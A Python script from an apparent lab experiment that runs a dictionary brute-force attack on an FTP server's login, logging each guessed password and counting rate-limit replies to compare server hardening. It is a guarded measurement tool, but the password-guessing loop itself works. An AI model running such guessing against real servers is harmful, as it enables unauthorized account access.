"""E2: dictionary attack against USER/PASS (spec section 6).

Fresh FTPConnection per attempt; stops on 230, --max-attempts, or
--max-seconds. 421 replies are counted, not slept on, to quantify
blocking under v2 (I2). Exit 0 even when the password is not found.

Usage:
    python attacks/e2_bruteforce/bruteforce.py --host 172.28.0.10 \
        --port 2121 --user alice \
        --wordlist attacks/e2_bruteforce/wordlist.txt \
        --out results/e2.jsonl --summary results/e2_summary.json \
        --label baseline --max-attempts 500 --timeout 3.0 --max-seconds 60
"""

from __future__ import annotations

import argparse
import json
import os
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", ".."))

from attacks.lab_guard import assert_in_lab  # noqa: E402
from client.connection import FTPConnection, FTPError  # noqa: E402


def _ensure_parent(path: str) -> None:
    parent = os.path.dirname(os.path.abspath(path))
    os.makedirs(parent, exist_ok=True)


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="E2 dictionary brute-force")
    ap.add_argument("--host", default="172.28.0.10")
    ap.add_argument("--port", type=int, default=2121)
    ap.add_argument("--user", default="alice")
    ap.add_argument("--wordlist", default="attacks/e2_bruteforce/wordlist.txt")
    ap.add_argument("--out", default="results/e2_bruteforce.jsonl")
    ap.add_argument("--summary", default=None, help="summary JSON (default: derived from --out)")
    ap.add_argument("--label", default="baseline")
    ap.add_argument("--max-attempts", type=int, default=500)
    ap.add_argument("--timeout", type=float, default=3.0)
    ap.add_argument("--max-seconds", type=float, default=60.0)
    args = ap.parse_args(argv)

    assert_in_lab(args.host)

    summary_path = args.summary
    if not summary_path:
        base, _ext = os.path.splitext(args.out)
        summary_path = base + "_summary.json"

    try:
        with open(args.wordlist, encoding="utf-8", errors="replace") as f:
            candidates = [ln.strip() for ln in f if ln.strip() != ""]
        _ensure_parent(args.out)
        _ensure_parent(summary_path)
    except OSError as e:
        print(f"ERROR: {e}", file=sys.stderr)
        return 2

    start = time.monotonic()
    attempts = 0
    blocked_421 = 0
    success = False
    found_password = None
    first_success_seconds = None
    histogram: dict[str, int] = {}

    out_fh = open(args.out, "w", encoding="utf-8")
    try:
        for idx, password in enumerate(candidates, start=1):
            if attempts >= args.max_attempts:
                break
            if time.monotonic() - start >= args.max_seconds:
                break
            attempts += 1
            t0 = time.monotonic()
            code = 0
            reply_text = ""
            ok = False
            conn = FTPConnection(args.host, args.port, timeout=args.timeout)
            try:
                conn.connect()
                r = conn.send_command("USER", args.user)
                if r.code == 331:
                    r = conn.send_command("PASS", password)
                code = r.code
                reply_text = r.raw
                ok = r.code == 230
            except FTPError as e:
                code = e.code if e.code is not None else 0
                reply_text = e.reply.raw if e.reply is not None else str(e)
            except Exception as e:
                code = 0
                reply_text = f"ERROR: {type(e).__name__}: {e}"
            finally:
                try:
                    conn.close()
                except Exception:
                    pass
            elapsed = time.monotonic() - t0
            if code == 421:
                blocked_421 += 1  # record only; never sleep (spec)
            histogram[str(code)] = histogram.get(str(code), 0) + 1
            out_fh.write(json.dumps({
                "attempt": idx, "password": password, "code": code,
                "reply": reply_text, "elapsed_s": round(elapsed, 6),
            }) + "\n")
            out_fh.flush()
            print(f"[{idx}] {password!r} -> {code} {reply_text} ({elapsed:.2f}s)", flush=True)
            if ok:
                success = True
                found_password = password
                first_success_seconds = round(time.monotonic() - start, 6)
                print(f"SUCCESS after {attempts} attempts: password={password!r}", flush=True)
                break
    finally:
        out_fh.close()

    total_seconds = time.monotonic() - start
    summary = {
        "label": args.label,
        "host": args.host,
        "user": args.user,
        "wordlist": args.wordlist,
        "attempts": attempts,
        "blocked_421": blocked_421,
        "success": success,
        "password": found_password,
        "total_seconds": round(total_seconds, 6),
        "attempts_per_second": round(attempts / total_seconds, 6) if total_seconds > 0 else 0.0,
        "first_success_seconds": first_success_seconds,
        "reply_histogram": histogram,
    }
    try:
        with open(summary_path, "w", encoding="utf-8") as f:
            json.dump(summary, f, indent=2)
            f.write("\n")
    except OSError as e:
        print(f"ERROR: {e}", file=sys.stderr)
        return 2
    print(
        f"Completed: {attempts} attempts in {total_seconds:.2f}s "
        f"success={success} blocked_421={blocked_421} summary={summary_path}",
        flush=True,
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
